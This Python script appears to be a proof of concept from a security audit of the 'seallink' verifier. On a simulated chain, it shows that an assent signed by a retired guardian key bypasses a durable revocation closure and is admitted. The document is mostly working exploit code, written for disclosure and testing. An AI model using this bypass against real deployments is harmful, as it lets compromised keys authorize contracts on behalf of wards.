#!/usr/bin/env python3
"""PoC for S3-NEW2 [HIGH — Brand-New Class I Code-Level Exploit]:
Complete Bypass & Zero-Write Failure of Durable Guardian `NAME_ROLE_CHANGED` Closures
on Ward Assents (`seallink-assent/1`), Ward Terminations (`seallink-termination/1`), and
Ward Identity-Link Statements (`seallink-statement/1`) in `verify_ward_approvals`!

Root cause (tools/seallink_verifier.py L10471-10475, L10618-10620, L10627-10628, L4760-4761):
  1. `verify_ward_approvals` computes `recent_blk_h` strictly from `payload["recent_block"]`
     (which exists ONLY on `seallink-grant/1` and is ALWAYS absent -> `None` on
     `seallink-assent/1`, `seallink-termination/1`, and `seallink-statement/1`!).
  2. Exploit A (Cross-Object Durable Closure Bypass at Exact Same tip_height):
     Guardian G_1's hot link.grant key K_A is compromised; cold owner broadcasts mempool
     rotation M1 (K_A -> K_B) at tip = 750000. Verifier V1 observes M1 while checking a
     ward `seallink-grant/1` and durably persists `NAME_ROLE_CHANGED(id/g1, K_A,
     retired_before_height=750001)` to FencedJournal.
     M1 is evicted from mempool at the EXACT SAME tip = 750000.
     Attacker holding retired K_A submits a live ward `seallink-assent/1` (contract assent)
     signed by retired K_A -> at L10619:
       `if g_ex_rbh is None or (recent_blk_h is not None and recent_blk_h < int(g_ex_rbh)):`
     evaluates `False or False` because `recent_blk_h is None` -> SKIPS the durable closure
     and RETURNS ADMIT at the EXACT SAME tip = 750000!
     Negative control A: Replaying the ward `seallink-grant/1` (which HAS recent_block)
     against the exact same FencedJournal IS refused GUARDIAN_INACTIVE!
  3. Exploit B (Zero-Write Failure When Observing M1 Directly on Ward Assent/Termination):
     When V1 observes M1 directly on a live ward `seallink-assent/1`, L10628 calls
     `_resolve_historical_role_policy(gnrec, "grant", ..., at_height=None)` -> returns `None`
     (L4760) -> refuses GUARDIAN_INACTIVE with ZERO closures persisted to FencedJournal!
     Upon M1 eviction, replaying BOTH the exact same ward `seallink-assent/1` AND a ward
     `seallink-grant/1` (`recent_block = 750000`) immediately RETURNS ADMIT!

Impl citations:
  - tools/seallink_verifier.py L4760-4761, L10471-10475, L10606-10654
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s3new2:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-s3new2:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    tip_h = 750000
    now = 1770000000
    ch_clean = make_chain(tip_h=tip_h, now=now)

    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    kw_o, kg1_o, kg1_ka, kg1_kb, kg1_s = kp("ward-o"), kp("g1-o"), kp("g1-ka"), kp("g1-kb"), kp("g1-s")
    kbob_o, kbob_gr = kp("bob-o"), kp("bob-gr")
    kd, ka, kc, k_bs, k_ss = kp("disp"), kp("arb"), kp("chal"), kp("bseal"), kp("sseal")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch_clean, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    g1_reg = {"txid": h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    g1_rec = add_name(ch_clean, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_ka["xonly"]}}, first_h=748000, upd_h=748100)

    bob_reg = {"txid": h32("bob-fu"), "vout": 0}
    bob_pin = {"name": "id/bob", "owner_policy": kbob_o["owner_pol"], "registration": bob_reg}
    add_name(ch_clean, "id/bob", bob_reg, kbob_o["owner_pol"], {"link": {"grant": kbob_gr["xonly"]}}, first_h=748000, upd_h=748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = h32("bseal"), h32("sseal"), h32("ros"), h32("vac"), h32("rseal")
    add_tx(ch_clean, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch_clean, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch_clean, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch_clean, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch_clean, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    disc_salt = h32("g1-disc")
    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144, "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1, "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(disc_salt, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"], "delay_blocks": 144, "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed", "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main", "origin_class": "agent", "request_sha256": h32("req-w"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": kw_o["xonly"], "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch_clean, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    w_reg = {"txid": h32("w-fu"), "vout": 0}
    w_bnd = {
        "binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main",
        "origin_id": oid, "owner_policy": kw_o["owner_pol"], "registration": w_reg, "seq": 1,
        "type": "seallink-name-binding/1",
    }
    w_bind_tx = h32("w-bind")
    ch_clean["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = w_bind_tx
    add_tx(ch_clean, w_bind_tx, 748500, {}, inputs=[w_in(ch_clean, bseal_tx, 0, key_info=k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=0).hex())
    add_name(ch_clean, "id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600)

    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], kg1_s["pk33"])}
    g1_rec_p = {
        "activation_mode": "initial", "active_policy": act_pol, "active_vout": 1, "genesis": GENESIS,
        "guardian": g1_pin, "issuer": iss_role_pin, "network": "main", "origin_id": oid,
        "prev_outpoint": {"txid": vac_tx, "vout": 0}, "revision": 1, "slot": 1,
        "term": {"mode": "indefinite"}, "type": "seallink-guardian/1",
    }
    g1_rec_env = sl.sign_envelope(g1_rec_p, [ki_cred["sk"]])
    g1_id = sl.object_id(g1_rec_p)
    g1_as_p = {
        "expires_at": ch_clean["block_times"]["748700"] + 3600, "genesis": GENESIS,
        "issued_at": ch_clean["block_times"]["748700"] - 60, "network": "main",
        "nonce": h32("g1-in-as"), "party_id": "g1", "party_name": "id/g1", "party_role": "guardian",
        "target_id": g1_id, "target_type": "seallink-guardian/1", "type": "seallink-assent/1",
    }
    g1_as_env = sl.sign_envelope(g1_as_p, [kg1_ka["sk"]])
    act_tx = h32("g1-act-tx")
    ch_clean["txs"][vac_tx]["outputs"]["0"]["spent_by_txid"] = act_tx
    add_tx(ch_clean, act_tx, 748700, {"1": {"script_pubkey_hex": sl.compile_script_policy(act_pol)[0].hex(), "value_sat": 1000}}, inputs=[{"prev_txid": vac_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g1_rec_env)).hex())
    ga_anc_tx = h32("g1-as-0x01")
    add_tx(ch_clean, ga_anc_tx, 748700, {}, opreturn_hex=sl.encode_opreturn(0x01, sl.content_addr(g1_as_env)).hex())

    ob = {
        "guardian_assent_anchors": {g1_id: ga_anc_tx}, "guardian_assents": [g1_as_env],
        "guardian_records": [g1_rec_env], "initial_guardian_disclosures": {"1": {"salt_hex": disc_salt}},
        "name_binding": w_bnd, "name_binding_txid": w_bind_tx, "origin": orig_env, "origin_anchor_txid": orig_atx,
    }

    # Build ch_mem: identical tip=750000 WITH mempool SIGHASH_ALL rotation M1 (K_A -> K_B) on id/g1!
    ch_mem = copy.deepcopy(ch_clean)
    last_g1_u = g1_rec["updates"][-1]
    m1_spk = bytes.fromhex(kg1_o["p2wpkh_spk"])
    m1_out = sl.encode_name_output("NAME_UPDATE", m1_spk, name=b"id/g1", value=sl.jcs_encode({"link": {"grant": kg1_kb["xonly"]}}))
    ch_mem["names"]["id/g1"]["mempool_updates"] = [{
        "op": "NAME_UPDATE",
        "txid": h32("g1-mempool-m1"),
        "vout": 0,
        "owner_policy": kg1_o["owner_pol"],
        "output_script_hex": m1_out.hex(),
        "prev_input": {
            "txid": last_g1_u["txid"],
            "vout": last_g1_u["vout"],
            "witness_policy": kg1_o["owner_pol"],
            "sighash_bytes": [0x01],
        },
    }]

    # Build BOTH a ward seallink-grant/1 (HAS recent_block) AND a ward seallink-assent/1 (NO recent_block) signed by K_A!
    grant_p = {
        "capabilities": [{"action": "mail/list", "target": "mailbox:id/ward1:inbox"}],
        "executor": {"key": kp("exec")["xonly"], "name": "d/mail"},
        "genesis": GENESIS,
        "guardian_context": {"event_class": "routine_read", "origin_id": oid, "revision": 1, "ward_name": "id/ward1"},
        "issuer": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg},
        "network": "main", "nonce": h32("g-nonce"),
        "not_after_height": tip_h + 10, "not_before_height": tip_h,
        "recent_block": bh(tip_h),
        "recipient": {"key": kp("rcpt")["xonly"], "mode": "key"},
        "revocation": {"mode": "window_only"}, "type": "seallink-grant/1",
    }
    grant_env = sl.sign_guardian_envelope(grant_p, [{"guardian_name": "id/g1", "revision": 1, "signers": [kg1_ka["sk"]], "slot": 1}])

    contract = {
        "clause_commitments": [sl.clause_commit(h32("c-salt"), {"text": "high-value ward contract"})],
        "contract_salt": h32("c-salt-top"), "genesis": GENESIS, "network": "main",
        "parties": [
            {"name_pin": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg}, "party_id": "ward", "role": "client", "ward_origin_id": oid},
            {"name_pin": bob_pin, "party_id": "bob", "role": "provider", "signing_policy": {"m": 1, "pks": [kbob_gr["xonly"]]}},
        ],
        "profile": "general/v1", "type": "seallink-contract/1",
        "window": {"not_after_height": tip_h + 500, "not_before_height": tip_h - 10},
    }
    cid = sl.object_id(contract)
    ward_as_p = {
        "expires_at": now + 3600, "genesis": GENESIS,
        "guardian_context": {"event_class": "contract_assent", "origin_id": oid, "revision": 1, "ward_name": "id/ward1"},
        "issued_at": now - 60, "network": "main", "nonce": h32("ward-as-n"),
        "party_id": "ward", "party_name": "id/ward1", "party_role": "client",
        "target_id": cid, "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    }
    ward_as_env = sl.sign_guardian_envelope(ward_as_p, [{"guardian_name": "id/g1", "revision": 1, "signers": [kg1_ka["sk"]], "slot": 1}])
    bob_as_p = {
        "expires_at": now + 3600, "genesis": GENESIS, "issued_at": now - 60, "network": "main",
        "nonce": h32("bob-as-n"), "party_id": "bob", "party_name": "id/bob", "party_role": "provider",
        "target_id": cid, "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    }
    bob_as_env = sl.sign_envelope(bob_as_p, [kbob_gr["sk"]])

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # ==================================================================
    # EXPLOIT A [Class I — Cross-Object Durable Closure Bypass at Exact Same tip=750000]:
    # 1. Verifier observes mempool M1 (K_A -> K_B) on ward grant -> writes durable
    #    NAME_ROLE_CHANGED closure with retired_before_height = 750001!
    # 2. M1 evicts at the EXACT SAME tip=750000 (ch_clean).
    # 3. Negative control: Replaying ward grant against j_a -> REFUSED GUARDIAN_INACTIVE!
    # 4. Positive exploit: Submitting live ward contract assent (seallink-assent/1, signed
    #    by the EXACT SAME durably closed K_A!) against j_a at the EXACT SAME tip=750000 ->
    #    L10619 skips closure because recent_blk_h is None -> RETURNS ADMIT!!
    # ==================================================================
    j_a = sv.FencedJournal(h32("j-a"), chain_scope=("main", GENESIS))
    wst_m, err_m = v.verify_origin_and_status(ob, clean_ch(ch_mem), journal=j_a)
    assert err_m is None and wst_m is not None
    ok_g1, err_g1, _ = v.verify_ward_approvals(grant_env, wst_m, clean_ch(ch_mem), journal=j_a)
    assert not ok_g1 and err_g1 == "GUARDIAN_INACTIVE", (ok_g1, err_g1)
    assert len(j_a.entries) == 1 and j_a.entries[0]["body"]["cause"] == "NAME_ROLE_CHANGED", j_a.entries

    # M1 is evicted (ch_clean, EXACT SAME tip_height=750000):
    # Negative control: ward grant IS still refused by durable closure in j_a!
    wst_c, err_c = v.verify_origin_and_status(ob, clean_ch(ch_clean), journal=j_a)
    assert err_c is None and wst_c is not None
    ok_g_ctrl, err_g_ctrl, _ = v.verify_ward_approvals(grant_env, wst_c, clean_ch(ch_clean), journal=j_a)
    assert not ok_g_ctrl and err_g_ctrl == "GUARDIAN_INACTIVE", (ok_g_ctrl, err_g_ctrl)

    # Positive Exploit A: live ward contract assent signed by retired, durably closed K_A -> ADMIT!!
    res_assent_bypass = v.verify_contract_assents(contract, [ward_as_env, bob_as_env], ob, clean_ch(ch_clean), journal=j_a)
    assert res_assent_bypass.verdict == "ADMIT", res_assent_bypass
    print(f"PASS [Class-I S3-NEW2 Exploit-A]: Durable guardian NAME_ROLE_CHANGED closure (blocking ward grant -> {err_g_ctrl}) is 100% BYPASSED on live ward contract assent at SAME tip={tip_h} -> {res_assent_bypass.verdict}!")

    # ==================================================================
    # EXPLOIT B [Class I — Zero-Write Failure When Observing M1 on Ward Assent]:
    # 1. Fresh verifier j_b observes mempool M1 directly via verify_contract_assents ->
    #    refuses GUARDIAN_INACTIVE, yet writes ZERO closures (L10628 at_height=None -> None)!
    # 2. M1 evicts (ch_clean, same tip=750000) -> BOTH the exact same ward contract assent
    #    AND the ward grant immediately resurrect -> ADMIT!!
    # ==================================================================
    j_b = sv.FencedJournal(h32("j-b"), chain_scope=("main", GENESIS))
    res_obs = v.verify_contract_assents(contract, [ward_as_env, bob_as_env], ob, clean_ch(ch_mem), journal=j_b)
    assert res_obs.verdict == "REFUSE" and res_obs.refusal_code == "GUARDIAN_INACTIVE", res_obs
    assert len(j_b.entries) == 0, f"Expected 0 closures due to L10628/L4760 bug, got {j_b.entries}"

    # M1 evicts -> BOTH ward contract assent AND ward grant resurrect!
    res_resurrect_as = v.verify_contract_assents(contract, [ward_as_env, bob_as_env], ob, clean_ch(ch_clean), journal=j_b)
    assert res_resurrect_as.verdict == "ADMIT", res_resurrect_as
    ok_resurrect_g, err_resurrect_g, _ = v.verify_ward_approvals(grant_env, wst_c, clean_ch(ch_clean), journal=j_b)
    assert ok_resurrect_g and err_resurrect_g is None, (ok_resurrect_g, err_resurrect_g)
    print("PASS [Class-I S3-NEW2 Exploit-B]: Observing mempool M1 on ward assent writes 0 closures (len=0) -> after M1 eviction, BOTH ward assent AND ward grant resurrect -> ADMIT!")


if __name__ == "__main__":
    main()
